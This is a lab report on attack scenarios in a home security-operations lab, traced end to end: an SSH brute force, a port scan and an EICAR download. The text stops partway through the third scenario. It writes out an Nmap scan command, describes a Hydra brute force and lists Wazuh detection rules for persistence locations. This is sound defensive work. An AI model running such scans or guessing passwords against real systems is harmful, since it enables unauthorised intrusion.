# Milestone 7: End-to-end scenarios

_Status: **done**. Step 0 (detection gaps) on 2026-12-10, 00:00–00:44 UTC; scenario 1 on 2026-12-10, 14:04–15:52 UTC; scenario 2 on 2026-12-10, 21:24–22:50 UTC (2026-12-11 Riyadh); scenario 3 (with the planned scenario 4 merged into it) on 2026-12-11, 13:53–15:22 UTC; scenario 5 on 2026-12-11/12, 23:33–01:25 UTC. Every step is an entry in [status.md](status.md) (7.0–7.48) and every lab change a row in [changelog.md](changelog.md)._

**Goal:** five attack scenarios (four since scenario 4 was merged into scenario 3 on 2026-12-11; the project goal allows 4–5), each taken through the whole pipeline (detect → enrich → case → investigate → respond → close), each with a playbook and measured times.

**How each scenario runs (RAM):** the laptop can't run all five VMs at once, so every scenario has two phases. Phase 1, attack and detection, live: Wazuh-SOC, aegis-victim and Kali, with soc-tools off; time-to-detect is measured here. Phase 2, Kali off and soc-tools on: `minisoc-replay.py` sends the stored alerts to IRIS and Shuffle, then enrichment, the approved response, the Velociraptor investigation and closure. The gap between the phases is reported separately.

| # | Scenario | Status |
|---|---|---|
| 0 | Close the detection gaps found in milestone 6 | **Done** (below) |
| 1 | SSH brute force from Kali | **Done** 2026-12-10 ([below](#scenario-1-ssh-brute-force-from-kali)) |
| 2 | Port scan and service discovery | **Done** 2026-12-10 ([below](#scenario-2-port-scan-and-service-discovery-from-kali)) |
| 3 | EICAR test file downloaded on aegis-victim from a MISP-listed host | **Done** 2026-12-11 ([below](#scenario-3-eicar-test-file-downloaded-from-a-misp-listed-host)) |
| 4 | Connection to a lab IP that MISP lists as malicious | **Merged into 3** (the download comes from MISP-listed Kali) |
| 5 | Password guessing that succeeds, then cron persistence with a beacon | **Done** 2026-12-12 ([below](#scenario-5-password-guessing-that-succeeds-then-cron-persistence-with-a-beacon)) |

## Step 0: closing the detection gaps

**Why:** the milestone 6 investigation found two privileged accounts on aegis-victim that Wazuh had seen being created, but the pipeline never raised them. Only alerts of level 10 and up become IRIS alerts, and account creation was level 8, deletion level 3. A new file in `/etc/sudoers.d` or an `authorized_keys` file raised no alert at all. Scenario 5 (persistence) would have slipped through, so the gaps were fixed before any scenario.

**What Wazuh's own rules did, tested with `wazuh-logtest` before any change** ([test lines](../wazuh/manager/tests/accounts-logtest.txt)):

| Change on the victim | Default rule | Level |
|---|---|---|
| `useradd` of a login account (UID 1000+) | 5902 | 8 |
| `userdel` | 5903 | 3 |
| `usermod -aG sudo` | **none: invisible** (a third gap, found by the test) | – |
| `gpasswd -a <user> sudo` | 2961 | 5 |
| `gpasswd -a <user>` to any other group | 2960 | 2 (below the alert threshold: nothing stored) |

**What was built:**

| Part | Where | Details |
|---|---|---|
| Rules 100300–100303, account changes | Wazuh-SOC | [minisoc_persistence_rules.xml](../wazuh/manager/rules/minisoc_persistence_rules.xml). Login account created (10, T1136.001), account deleted (10, T1531), account added to `sudo`, `admin`, `wheel`, `docker` or `lxd` with `usermod` or `gpasswd` (12, T1098). System accounts (UID below 1000) and ordinary groups stay at Wazuh's levels |
| Rules 100310–100313, persistence locations | Wazuh-SOC | Same file. File integrity events for sudoers (12, T1548.003), `authorized_keys` (12, T1098.004), cron (10, T1053.003) and systemd units (10, T1543.002) |
| Real-time file monitoring | aegis-victim's agent | [ossec.conf excerpt](../lab-vms/aegis-victim/ossec.conf-syscheck-persistence.excerpt.txt): `/etc/sudoers`, `/etc/sudoers.d`, `/etc/crontab`, `/etc/cron.d`, `/var/spool/cron/crontabs`, `/etc/systemd/system`, and `authorized_keys` under `/root/.ssh` and `/home`. Changes are recorded with a diff (`report_changes`), except for systemd units |
| Regression test | Wazuh-SOC | 9 log lines and the expected `wazuh-logtest` result, compared with `diff` ([tests](../wazuh/manager/tests/README.md)). Run before every restart of the manager after a rule change |
| Live test | aegis-victim | [test-persistence-detections.sh](../lab-vms/aegis-victim/test-persistence-detections.sh): makes each change once (test account `mst-test` with no password, comment-only sudoers and cron files, a unit file that is never enabled, a key line that isn't a key) and undoes everything on exit |

**Live result (second run, 2026-12-10 00:31:51–00:33:28 UTC): 14 of 14 changes alerted**, each 0–2 s after the change on the victim; the IRIS alert checked (#48) was created 2 s after its event.

| Change | Alert | Level |
|---|---|---|
| Account `mst-test` created | 100300 | 10 |
| `usermod -aG sudo` | 100302 | 12 |
| `gpasswd -a mst-test lxd` | 100303 | 12 |
| `authorized_keys` added, removed | 100311 ×2 | 12 |
| File in `/etc/sudoers.d` added, removed | 100310 ×2 | 12 |
| File in `/etc/cron.d` and a user crontab, each added and removed | 100312 ×4 | 10 |
| Unit file in `/etc/systemd/system` added, removed | 100313 ×2 | 10 |
| Account deleted | 100301 | 10 |

**The mistake the live test caught.** The first live run raised 13 of 14: `gpasswd -a mst-test lxd` raised nothing. The `gpasswd` rule had been built on top of Wazuh's rule 2961, which only matches the group `sudo`, and the logtest line used `sudo`, so the test passed. For any other group Wazuh stops at rule 2960 (level 2), and the custom rule was never even tried. The fix makes rule 100303 a child of both 2960 and 2961: Wazuh tries a matched rule's children in order and keeps the first match, so for `sudo` 2961 always wins first. The real `lxd` line is now line 9 of the regression test. **Lesson: test every value a rule is meant to catch, not just the one the parent rule already covers.**

**Checked before closing anything:** IRIS had 29 new alerts, not the 27 expected. A search of the Wazuh archive explained the 2 extra ones: `crontab` saves a crontab by writing a temporary file (`tmp.XXXXXX`) in the spool folder and renaming it, and the real-time monitor caught that short-lived file in the second run (not in the first: it's a race). All 29 were closed in one batch as *Legitimate* (detection test).

![IRIS: the test alerts closed in one batch update](screenshots/m7-0-1-iris-test-alerts-closed.png)

**Left as is, on purpose:**
- The crontab temporary-file alerts: they come from the same real edit and add at most 2 alerts per change.
- The laptop (agent 001) stays outside the IRIS scope. Its Sysmon rules raise 40–130 alerts of level 10+ a day, and on 2026-12-09 Sysmon **dropped registry events** from a full driver queue (rule 61643), a visibility gap. Both go into the laptop Sysmon tuning item.

## Scenario 1: SSH brute force from Kali

**Run:** 2026-12-10, phase 1 14:04–14:22 UTC, phase 2 14:30–15:52 UTC. **Case:** IRIS #3, closed 15:42 UTC as *True positive without impact*. **Playbook:** [ssh-brute-force.md](../playbooks/ssh-brute-force.md). **Attack files:** [scenarios/1-ssh-bruteforce](../scenarios/1-ssh-bruteforce/README.md).

**The attack:** Hydra on Kali (192.168.56.40) tried 6 usernames (`root admin ubuntu test oracle labadmin`) with 8 common passwords against SSH on aegis-victim: 48 guesses in 37.5 s, none valid. A **failed** brute force was chosen on purpose (the shorter option); "did the attacker get in, and what did they do?" belongs to scenario 5. The script sends nothing until four guards pass: it runs on Kali, Kali's clock is synced, Kali's NAT link is down, and 192.168.56.30 answers ARP with the victim's MAC address.

**The clock guard mattered.** Kali's first time sync came 4 min 20 s after boot (the notes said about 2 minutes), and before it Kali's clock was 2.5 s off, more than the detection time being measured. The first run of the script stopped at the guard; the second ran after the sync.

### Detection (phase 1, soc-tools off)

157 Wazuh alerts mentioned 192.168.56.40, all on aegis-victim; **33 at level 10 or more** (25 × 100200, 3 × 100202, 3 × 5551, 1 × 5712, 1 × 5763), the alerts that become IRIS alerts and Shuffle runs.

| Time (UTC) | After the start | Event |
|---|---|---|
| 14:16:59.376 | −0.03 s | The script's guard ping, seen by Suricata (`GPL ICMP PING *NIX`) |
| 14:16:59.404 | 0 | Hydra starts (Kali's clock) |
| 14:16:59.785 | +0.4 s | Suricata: `ET SCAN Potential SSH Scan` |
| **14:17:01** | **≈ 2 s** | **First Wazuh alerts at level 10+**: Suricata records and signatures from a MISP-listed IP (100200, 100202) |
| 14:17:05 | +6 s | 5763: brute force against real accounts (`root`, `labadmin`), from the victim's own logs |
| 14:17:07 | +8 s | 5551: PAM, multiple failed logins |
| 14:17:09 | +10 s | 5712: brute force against non-existent users |
| 14:17:36.9 | +37.5 s | Hydra ends, 0 valid passwords |

The two clocks agree: Kali sent the guard ping 28 ms before its own start timestamp, and Suricata on the victim stamped it at that moment. Alert times are stored to the second, so time-to-detect is "about 2 s". The same number of level-10+ alerts (33) showed in the Wazuh dashboard with `agent.name:aegis-victim and (data.srcip:"192.168.56.40" or data.src_ip:"192.168.56.40") and rule.level >= 10`.

![Wazuh: the 33 alerts of level 10+ from Kali during the brute force](screenshots/m7-1-1-wazuh-bruteforce-alerts.png)

### Response, investigation and closure (phase 2, Kali off, soc-tools on)

- **Replay:** `minisoc-replay.py` (dry run, then `--send --max 40`, 20 s apart) sent the 33 stored alerts to IRIS and Shuffle, 14:36:5x–14:47 UTC, 33 of 33 without errors. One later alert was left out on purpose: Suricata's flow summary of the guard ping (14:22:04, written when the flow timed out), a duplicate of IRIS alert #50.
- **Enrichment** (14:36:58, IRIS alert #50): *HIGH*, "the Wazuh rule matched a MISP indicator; live check: no answer" (MISP stays off for RAM; Wazuh's daily copy of MISP's indicators did the matching). Lab IPs go to MISP only, so nothing was sent to VirusTotal or AbuseIPDB.
- **Containment:** one approval for the whole burst: Discord's *APPROVAL NEEDED* message (no link in it, by design) at 14:37 UTC, **Continue at 14:40:11 UTC** with the note "S1: SSH brute force from .40 (48 failed guesses, MISP match), block 10 min". Wazuh rule 651 (blocked) at 14:40:13 and 652 (lifted) at 14:50:12, 600 s later.
- **Investigation:** Velociraptor collection `F.DCDC404RE1SIS` (15:15:12 UTC) on the victim, without logging in: `Linux.Sys.LastUserLogin` (31 logins in `wtmp`: `labadmin` × 27 and `svc_backup` × 4, **all from 192.168.56.1**; the last, 14:10:10, was the analyst's own sensor check) and `Linux.Network.NetstatEnriched` (6 sockets, none to or from .40). Together with Wazuh (no 5715 or 40112 for .40), three independent sources say the attack failed.
- **Case #3:** the 33 alerts merged into one case (IOC 192.168.56.40, asset aegis-victim *not compromised*), classification *Intrusion-Attempts: Login attempts*, severity Medium, a closing note with the question, evidence, timeline and metrics; closed 15:42 UTC as *True positive without impact*. Two stray milestone 5 test alerts (#8, #9, 2026-12-07) were closed as *Legitimate* first.

![IRIS alert #50: Shuffle's enrichment and the approved containment](screenshots/m7-1-2-iris-enrichment-and-containment.png)

![Velociraptor: every login on the victim, grouped by source](screenshots/m7-1-3-velociraptor-logins-by-source.png)

![IRIS case #3, closed](screenshots/m7-1-4-iris-case3-closed.png)

![Discord: the approval request (14:37 UTC) and the response after Continue (14:40 UTC)](screenshots/m7-1-6-discord-approval-and-response.png)

### Metrics

| Metric | Value |
|---|---|
| Time to detect, network sensor | about 2 s |
| Time to detect, host logs (5763) | about 6 s |
| Phase gap (attack end to replay) | about 19 min (lab RAM constraint) |
| Time to respond (enrichment comment to approved block) | 3 min 13 s |
| Approval request in Discord to decision | about 3 min (14:37 to 14:40:11) |
| Time to close (first IRIS alert 14:36:58 to case closed 15:42) | about 65 min, of which about 40 min went to the alert storm below |
| Alerts → approvals → cases | 33 → 1 → 1 |

### The alert storm during scenario 1

At 14:41 and 14:50 UTC, while the replay ran, IRIS filled up with **"Possible kernel level rootkit"** alerts (Wazuh rule 521, level 11) from **soc-tools**: 338 by 14:53.

- **What they were:** 336 said *"Anomaly detected in file '/var/lib/docker/rootfs/overlayfs/<id>/…'. Hidden from stats, but showing up on readdir"*, all inside the root filesystems of **two containers** (202 and 134 alerts), Python/Alpine images, i.e. Shuffle app containers. The other 2 were *"Process … hidden from /proc"* (14:30:22 at boot, 14:43:36 during the replay).
- **Root cause:** rootcheck runs a full scan at every agent start, so at every boot of soc-tools. Phase 2 boots soc-tools and immediately makes Shuffle start and remove dozens of short-lived containers. The scan listed a container's directory, the container was removed, the files could no longer be opened, and each one was reported as hidden. A known false-positive pattern; the "hidden process" alerts are the same race for processes.
- **Blast radius:** rule 521 is level 11 on a lab agent, so every alert went to **IRIS (338) and Shuffle (337)**. With Shuffle's runner limited to 2 runs at a time, soc-tools hit a **load average of 22.8 on 2 vCPUs** with 312 MB of memory left, and the backlog would have run for more than an hour, posting an IRIS comment and a Discord message per run.
- **Handled like an incident:**
  1. *Contain:* stopped only `shuffle-orborus` (the runner), 14:57 UTC; the backend kept accepting webhooks and the queue stayed intact. Load fell to 8.5 within a minute.
  2. *Fix at the source:* soc-tools' agent got `<ignore type="sregex">^/var/lib/docker/rootfs/</ignore>` ([excerpt](../lab-vms/soc-tools/ossec.conf-rootcheck-docker.excerpt.txt)), 14:59 UTC. The next scan took **50 s instead of about 23 min** and reported **0** container-filesystem anomalies. Trade-off: the hidden-file check no longer looks inside running containers' filesystems; the host's own directories and the hidden-process, port and interface checks are unchanged.
  3. *Clean up precisely:* [minisoc-queue-report.sh](../tools-vm/shuffle/minisoc-queue-report.sh) and [minisoc-queue-purge.py](../tools-vm/shuffle/minisoc-queue-purge.py) (dry run first) deleted **274 queued rule-521 runs and their 268 EXECUTING records**, and **kept 14 queued brute-force runs** (13 × 100200, 1 × 5551) that had been stuck behind the storm; orborus then finished those. The rule-521 alerts in IRIS were closed as *False Positive*.
- **Design gap found:** the Wazuh → IRIS and Wazuh → Shuffle integrations have no storm protection, so one noisy rule floods the case queue and the automation. Backlog: a per-rule rate limit or aggregation in `custom-iris.py` and `custom-shuffle.py`.

![Discord during the storm: rootkit false positives, with one real brute-force alert buried among them](screenshots/m7-1-7-discord-rootkit-storm.png)

![Discord after the purge: the kept brute-force runs finishing (15:09 UTC)](screenshots/m7-1-8-discord-kept-runs-after-purge.png)

### Other findings

- **IRIS 2.4.29: "merge several alerts into a new case" without a case template fails** with `local variable 'case_template_title_prefix' referenced before assignment`, and it is not atomic: the 33 alerts were left marked *Merged* with no case. Workaround (in the playbook): merge one alert into a new case, then the rest into that existing case.
- **A late flow record can re-trigger a block offer.** Suricata writes a flow summary when the flow times out (here 5 minutes after the ping), and Shuffle's de-duplication keys on the IP plus the 10-minute slice of the *alert's* time, so a late record falls into a new slice. It wasn't replayed here; options: key on a longer window, or never offer a block for `event_type: flow`.
- **The Velociraptor client on the victim used about 1,950 s of CPU in its first 66 minutes** (mostly system time), likely a tight reconnect loop while the server was off in phase 1. To measure in scenario 2.
- **Shuffle's queue in 2.3.0 only points at runs:** the queue documents' `execution_argument` is empty; the alert is in the run record.
- **The November logins from 192.168.56.108** left no record in the victim's `wtmp` (only .1 appears), so they weren't interactive sessions.

### Session end

Shuffle's session-end routine: 0 waiting runs; **101 of 152 run records still held the responder password** (finished `minisoc-enrich` runs) and were deleted, with the orphaned run `f363b81d…` of 2026-12-03; indices merged; all six secrets found in **0 places**; Shuffle stopped. Shutdown 15:51–15:52 UTC with snapshots `m7-s1-done-2026-12-10` on aegis-victim and soc-tools (Wazuh-SOC unchanged, no snapshot).

Scenario 1 touches the security operations and incident response material in CompTIA CySA+ CS0-004: brute-force indicators, SIEM scoping, threat-intel matching, approval-gated containment, corroborating evidence from the endpoint, false-positive analysis and tuning, and case documentation.

## Scenario 2: port scan and service discovery from Kali

**Run:** 2026-12-10 (UTC; 2026-12-11 in Riyadh), rules and phase 1 21:24–22:02 UTC, phase 2 22:02–22:50 UTC. **Case:** IRIS #4, closed about 22:41 UTC as *True positive without impact*. **Playbook:** [port-scan.md](../playbooks/port-scan.md). **Attack files:** [scenarios/2-port-scan](../scenarios/2-port-scan/README.md).

**The attack:** Nmap on Kali (192.168.56.40) against aegis-victim, with the same command as the milestone 1 test so the two runs can be compared: `nmap -sS -sV -O -T4 -n 192.168.56.30` (SYN scan of the 1,000 most common TCP ports, service versions, OS guess, no DNS). 11.97 s; 22/tcp open (OpenSSH 9.6p1 Ubuntu 3ubuntu13.20), 999 ports closed, no exact OS match. The script has the same four guards as scenario 1 and asks for the sudo password *before* printing its start time, so typing doesn't blur the timing.

### Before the attack: one alert per probed port

Kali is on the MISP indicator list (test event 438). Each probed port leaves one Suricata `flow` record with no application protocol, and each of those matched rule 100200 at **level 10**: a 1,000-port scan would have meant about **1,000 IRIS alerts and 1,000 Shuffle runs** (milestone 2 flagged this as still open). Nmap's OS detection adds about 40 malformed packets, and Suricata's decoder events about them (`SURICATA ICMPv4 unknown code`, `SURICATA TCP wscale over maximum`) matched 100202 at **level 12**.

**Decision (the user's, before the run): fix it in the rules, not with a rate limit in the integrations.** Three rules in [misp_ioc_rules.xml](../wazuh/manager/rules/misp_ioc_rules.xml):

| Rule | Level | What it does |
|---|---|---|
| 100206 | 5 | A Suricata `flow` record from a MISP-listed **source** with no application protocol: a probe. Stays searchable as context. It sits after 100204 in the file, because Wazuh tries a rule's children in file order, so flows that carry a protocol still go to 100204/100205 |
| 100207 | 12 | **One alert per scan:** 20 probe records from the same source within 2 minutes (`frequency="20" timeframe="120"`, `same_field src_ip`), then quiet for 10 minutes (`ignore="600"`). ATT&CK T1046 |
| 100208 | 6 | Suricata's own decoder and stream events (signature starting `SURICATA `) from a MISP-listed IP: malformed packets, not an attack signature |

Only the inbound side is lowered: a lab host that opens a connection **to** a MISP-listed IP (100201) keeps level 10 even with no data, because that is the command-and-control case of scenario 4. A test set of 30 records ([scan-logtest.jsonl](../wazuh/manager/tests/scan-logtest.jsonl)) checked every branch; 100207 fired exactly once, on the 20th probe; the two earlier test sets still passed.

### Detection (phase 1, soc-tools off)

**1,123 Wazuh alerts mentioned 192.168.56.40, all on aegis-victim; 19 at level 10 or more.** Without the new rules, about 1,122 would have been level 10 or more.

| Rule | Level | Count | What |
|---|---|---|---|
| 100206 | 5 | 1,064 | Probe records (one per probed port, plus the OS-detection and service probes) |
| 100208 | 6 | 39 | Suricata decoder events from the OS-detection packets (the same 39 as in milestone 1) |
| 100202 | 12 | 12 | Real signatures: 5 × `ET SCAN NMAP OS Detection Probe`, 4 × `ET SCAN Suspicious inbound to …` (database ports), `ET SCAN Potential SSH Scan`, `ET SCAN Potential VNC Scan`, and the guard's ping |
| 100205 | 10 | 5 | Nmap `-O`'s UDP probe to a closed port (34132), sent with junk data, so `app_proto: failed`; one per OS-detection try (no exact match, so Nmap tried 5 times) |
| 100200 | 10 | 1 | The `ssh` record of the `-sV` probe of port 22 |
| 100204 | 5 | 1 | Its flow summary |
| **100207** | **12** | **1** | **The scan summary** |

| Time (UTC) | After the start | Event |
|---|---|---|
| 21:56:57.986 | −5.6 s | The guard's ping (`GPL ICMP PING *NIX`), before the sudo prompt |
| 21:57:03.577 | 0 | Nmap starts |
| 21:57:03.918 | +0.34 s | Suricata: first `ET SCAN Suspicious inbound …` |
| **21:57:04** | **≈ 1 s** | **First Wazuh alerts at level 10+** (100202) |
| 21:57:15.612 | +12 s | Nmap ends |
| 21:57:40–21:57:50 | +37–47 s | 5 × 100205 (the UDP probes' flows) |
| 22:00:12–22:00:21 | +3 min 9 s to +3 min 18 s | All 1,064 probe records arrive in one burst, when Suricata times the flows out |
| **22:00:17** | **+3 min 14 s** | **100207: "MISP-listed IP 192.168.56.40 probed many ports or hosts within 2 minutes"** |
| 22:00:18 | | 100200 (the `ssh` record, written at flow end) |
| 22:02:20 | | The guard ping's ICMP flow record (ICMP flows time out after 5 minutes): now 100206, level 5. In scenario 1 this late record was a level-10 alert that missed the replay |

**Two detection times.** The individual probes were flagged within about a second (network sensor, MISP match plus Suricata signatures), but the alert that says *this is a port scan* came 3 min 14 s after the start: Suricata writes a flow record only when the flow times out, so a correlation rule built on flow records can't be faster than the flow timeout.

**Compared with milestone 1** (same command, 2026-11-23, before MISP and these rules): 51 Suricata alerts reached Wazuh at level 3, none of them ever shown to an analyst. Now the same recon gives 19 alerts worth a look and one alert that names it.

![Wazuh: the 19 alerts of level 10+ from the scan](screenshots/m7-2-1-wazuh-scan-level10-alerts.png)

![Wazuh: the per-port probe records at level 5 and the one scan alert (1,066 hits including the late ICMP flow)](screenshots/m7-2-2-wazuh-scan-probe-records.png)

### Response, investigation and closure (phase 2, Kali off, soc-tools on)

- **Replay:** soc-tools booted, Shuffle started at 22:09:51 and its backend answered after 68 s. `minisoc-replay.py`: dry run **19 in scope**, then `--send`, 22:13:00–22:22:55, 19 of 19 without errors (about 31 s per alert: the 20 s pace plus the IRIS and Shuffle calls). IRIS alerts #420–#438.
- **Enrichment:** Shuffle's comment on the scan alert #437 (22:23:08): *HIGH*, "the Wazuh rule matched a MISP indicator; live check: no answer" (MISP itself is stopped for RAM; lab IPs go to MISP only, never to VirusTotal or AbuseIPDB).
- **Containment:** **Continue at 22:14:52 UTC** (note: "MISP-listed IP 192.168.56.40 scanning aegis-victim (T1046); temporary block approved"); one `PUT /active-response` from `shuffle-responder` in the Wazuh API log; rule 651 at 22:14:53. The 22:00 alerts fell into a new 10-minute slice and produced a **second offer** for the same IP, answered **Stop** at about 22:24 ("duplicate offer, block already active").
- **The block lifted 134 s late:** `firewall-drop` removed the rule at 22:27:06, **734 s** after adding it (600 s configured; scenario 1: exactly 600 s). Only one API call reached Wazuh, no second add reached the victim, and it was the first block since the victim booted, so it isn't the repeated-offender timeout. Cause not found; watch for it in scenario 3.
- **Investigation:** Velociraptor collection `F.DCDIIJKGNF1S0` (22:35:58 UTC), two questions:
  1. *What did the attacker learn?* `Linux.Network.NetstatEnriched`: 6 sockets. The only port listening on a reachable address is **22/tcp, held by systemd (PID 1)**: Ubuntu 24.04 uses socket activation for SSH, so systemd holds the port and starts sshd per connection. DNS (systemd-resolved) listens on 127.0.0.53 and 127.0.0.54 only. The other two sockets are the Wazuh agent (to .105:1514) and the Velociraptor client (to .20:8000). The host's own view matches Nmap's: nothing exposed that Nmap missed.
  2. *Did anything follow the scan?* `Linux.Sys.LastUserLogin`: 36 logins, `labadmin` × 32 and `svc_backup` × 4 (2026-11-17), **all from 192.168.56.1**; no socket to or from .40; no level-10+ Wazuh alert from .40 after 22:00:18.
- **Case #4:** alert #437 (100207) merged into a new case, the other 18 into it (the IRIS batch-merge workaround from scenario 1); asset aegis-victim *not compromised*; IOC 192.168.56.40; closing note with both questions, timeline and metrics; classification *Information-Gathering: Scanning*; severity **Low** (recon only, contained, no follow-up); **closed about 22:41 UTC as *True positive without impact***.

![IRIS: the replayed alerts and Shuffle's enrichment comment on the scan alert](screenshots/m7-2-3-iris-alerts-and-enrichment.png)

![IRIS case #4 with its 19 alerts](screenshots/m7-2-4-iris-case4-opened.png)

![Velociraptor: logins by source and the socket list on the victim](screenshots/m7-2-5-velociraptor-logins-and-sockets.png)

![IRIS case #4, closed](screenshots/m7-2-6-iris-case4-closed.png)

![IRIS case #4: the closing note](screenshots/m7-2-7-iris-case4-closing-note.png)

![Discord: the scan's signatures, the approval request and the response (times in Riyadh, UTC+3)](screenshots/m7-2-8-discord-scan-approval-response.png)

![Discord: the scan summary 100207 arriving later and the second block offer](screenshots/m7-2-9-discord-scan-second-offer.png)

### Metrics

| Metric | Value |
|---|---|
| Time to detect (first Wazuh alert at level 10+) | about 1 s (Suricata 0.34 s) |
| Time to recognise the scan as a scan (100207) | 3 min 14 s (Suricata's flow timeout) |
| Phase gap (attack end to replay) | about 16 min (lab RAM constraint) |
| Time to respond (first replayed alert to approved block) | 1 min 52 s |
| Block duration | 734 s (600 s configured) |
| Time to close (first IRIS alert 22:13 to case closed about 22:41) | about 28 min |
| Alerts → level 10+ → approvals → cases | 1,123 → 19 → 1 (plus 1 declined duplicate) → 1 |

### Other findings

- **The late-flow gap is real.** The 19 alerts spanned two of Shuffle's 10-minute slices (21:57 and 22:00), so the same attacker was offered twice. The fix is still open: key the de-duplication on a longer window, or never offer a block for `event_type: flow`.
- **The Velociraptor client on the victim is busy while connected, not while disconnected.** 6 s of CPU in its first 4 min 48 s (server off), 1,080 s at 53 min, 1,498 s at 67 min: **418 s in the last 13 min 26 s with the server up**, about half a CPU, mostly system time. Yesterday's guess (a reconnect loop while the server is off) is wrong. Next: look at the client's event monitoring artifacts and its logs.
- **Integration rate limit:** not needed for this scenario once the rules were fixed; it stays in the backlog as storm protection for other noisy rules.
- **Laptop noise in the same window:** 22 level-10+ alerts from agent 001 (Sysmon rules 61634, 92058, 92213, 92041 and one rule 204 "agent event queue flooded"), outside the IRIS scope. Backlog: Sysmon tuning.

### Session end

Shuffle's session-end routine: 0 waiting and 0 executing runs; **18 of 69 run records held the responder password** (the 17 runs that offered nothing and the run answered with Stop; the approved run was clean, as finding 12 predicts) and were deleted; indices merged; all six secrets found in **0 places**; Shuffle stopped. Shutdown 22:49 UTC with snapshots `m7-s2-done-2026-12-10` on aegis-victim, soc-tools and Wazuh-SOC (rules changed). Hands-on time: about 1 h 26 min, with no storm this time.

Scenario 2 touches the security operations and incident response material in CompTIA CySA+ CS0-004: reconnaissance indicators, correlation rules and alert tuning against alert fatigue, validating detections before deploying them, threat-intel matching, approval-gated containment and its verification, attack-surface validation from the endpoint, and case documentation.

## Scenario 3: EICAR test file downloaded from a MISP-listed host

**Run:** 2026-12-11 (UTC), preparation and phase 1 13:53–14:28, phase 2 14:28–15:22. **Case:** IRIS #5, closed about 15:11 UTC as *True positive without impact*. **Playbook:** [malicious-file-download.md](../playbooks/malicious-file-download.md). **Attack files:** [scenarios/3-eicar-download](../scenarios/3-eicar-download/README.md).

**Decisions (the user's, before the run, all three recommended options):**

1. **Kali serves the file, and scenario 4 is merged into this one.** Kali is MISP test indicator event 438, so the download is also "a connection to a known-bad host", which is what scenario 4 was meant to show. One run covers both; milestone 7 now has four scenarios, about 1.5–2 h shorter.
2. **The host side catches the file with real-time file monitoring only** (no Suricata file hashing).
3. **Response: Velociraptor collects the file into the case as evidence, then it is deleted by hand**, on top of the usual approved block of the source.

**The attack:** Kali serves only `eicar.com` (the EICAR anti-virus test file, 68 bytes, harmless by design) on 192.168.56.40:8080; on the victim, `labadmin` downloads it with `curl` into `~/Downloads`. Neither script contains the EICAR string: it is built from base64 on Kali, so Windows Defender on the laptop never touches the repository. Both scripts have hostname, clock, NAT and ARP guards.

### Before the attack: a tripwire for downloaded files

Wazuh has no antivirus, and its file rules for a new or changed file (554, level 5; 550, level 7) stay below the level-10 scope of IRIS and Shuffle. Two changes:

| Part | Where | Details |
|---|---|---|
| Rule 100400 | Wazuh-SOC | [minisoc_download_rules.xml](../wazuh/manager/rules/minisoc_download_rules.xml): a new or changed file under `/home/<user>/Downloads/` → level 10, T1105 (Ingress Tool Transfer). 550 is included because a download can show first as an empty file, then as a change |
| Real-time monitoring of `~/Downloads` | aegis-victim's agent | [ossec.conf excerpt](../lab-vms/aegis-victim/ossec.conf-syscheck-downloads.excerpt.txt): `realtime`, all three hashes, no `report_changes` (Wazuh would otherwise keep its own copy of every downloaded file) |

Before the restart, the three older test sets (milestone 2 MISP, step 0 accounts, scenario 2 scan) still passed. Rule 100400 can't be fed to `wazuh-logtest` (file events come from the agent), so it was tested live: **a harmless file in `~/Downloads` raised 100400 at level 10 in 12 ms**, with the same SHA-256 the victim printed. That also settled an open question: the persistence block already watches `/home` for `authorized_keys` files only, and the more specific Downloads entry wins.

**What the network sensor could see:** seven rules in the victim's ET Open set mention EICAR. Two are enabled (*ET EXPLOIT Possible Symantec Malicious MIME Doc Name Overflow (EICAR)*, sid 2022932/2022933), but they need a MIME part with a 78-character `name=` before the EICAR text; four are disabled; one needs a Kaspersky `X-Powered-By` header. So no signature was expected to name the file, and none did.

### Detection (phase 1, soc-tools off)

| Time (UTC) | After the start | Event | Rule (level) |
|---|---|---|---|
| 14:25:27.037 | 0 | `curl` starts on the victim | |
| 14:25:27.081 | +44 ms | Suricata: `http` record and `ET HUNTING curl User-Agent to Dotted Quad` | |
| **14:25:27.108** | **+71 ms** | **Wazuh: new file `eicar.com` in Downloads, 68 bytes, MD5/SHA-1/SHA-256 recorded** | **100400 (10)** |
| 14:25:30.646 | +3.6 s | MISP IOC + the curl signature | 100202 (12) |
| 14:25:30.648 | +3.6 s | `http` to a MISP-listed destination | 100201 (10) |
| 14:25:30.651 | +3.6 s | `fileinfo` record for `/eicar.com` | 100203 (5) |
| 14:26:50 | +1 min 23 s | Flow summary of the HTTP connection | 100204 (5) |
| 14:30:46 | +5 min 19 s | The download script's own guard ping: its ICMP flow to the MISP-listed IP, written when the flow timed out | 100201 (10) |

**6 alerts, 4 at level 10 or more.** The host side was faster than the network side: real-time file monitoring reported the file 24 ms after `curl` finished, while Suricata's records took 3.6 s to reach Wazuh (the agent reads `eve.json` in batches). The victim's sensor wrote exactly one `alert`, `http`, `fileinfo` and `flow` record for the download.

![Wazuh: the six alerts of the download, from the file event to the late ping flow](screenshots/m7-3-1-wazuh-eicar-alerts.png)

### Response, investigation and closure (phase 2, Kali off, soc-tools on)

- **Replay:** soc-tools booted at about 14:37; Shuffle started at 14:38:27 and its backend answered after 64 s. `minisoc-replay.py` for 14:25–14:40 (which leaves out the 14:17 test file): **4 in scope, 4 of 4 sent**. IRIS alerts #439–#442.
- **Enrichment, the project's first real hash lookup:** IRIS alert #439 (100400) at 14:41:18; Shuffle's comment at 14:41:38: *Assessment: HIGH*, **VirusTotal: 65/73 engines malicious, label `virus.eicar/test`, 68 bytes**. A file event became a known-bad file in 20 s.
- **Containment of a destination:** for an outgoing connection, the workflow skips the victim's own (allowlisted) address and offers the other side. **Continue at 14:43:33** (note: the file, the hash, MISP event 438, 600 s); `PUT /active-response` by `shuffle-responder`, `firewall-drop` added the DROP rules the same second, rule 651 at 14:43:35. The guard ping's late flow fell into the next 10-minute slice and produced a **second offer**, answered **Stop** at 14:44. **The block lifted after 601 s** (14:53:34): scenario 2's 134 s delay did not repeat.
- **Investigation (Velociraptor),** following [investigate-endpoint-velociraptor.md](../playbooks/investigate-endpoint-velociraptor.md):
  1. *Did it run, and is anything still talking to .40?* `Linux.Sys.Pslist` + `Linux.Network.NetstatEnriched` (`F.DCE0U1LMR0DSK`, 14:56:06): no process with `Downloads`, `eicar` or .40 in its path or command line; 7 sockets, all expected (SSH and DNS listening, the analyst's SSH session from .1, the Wazuh agent, the Velociraptor client), none with .40.
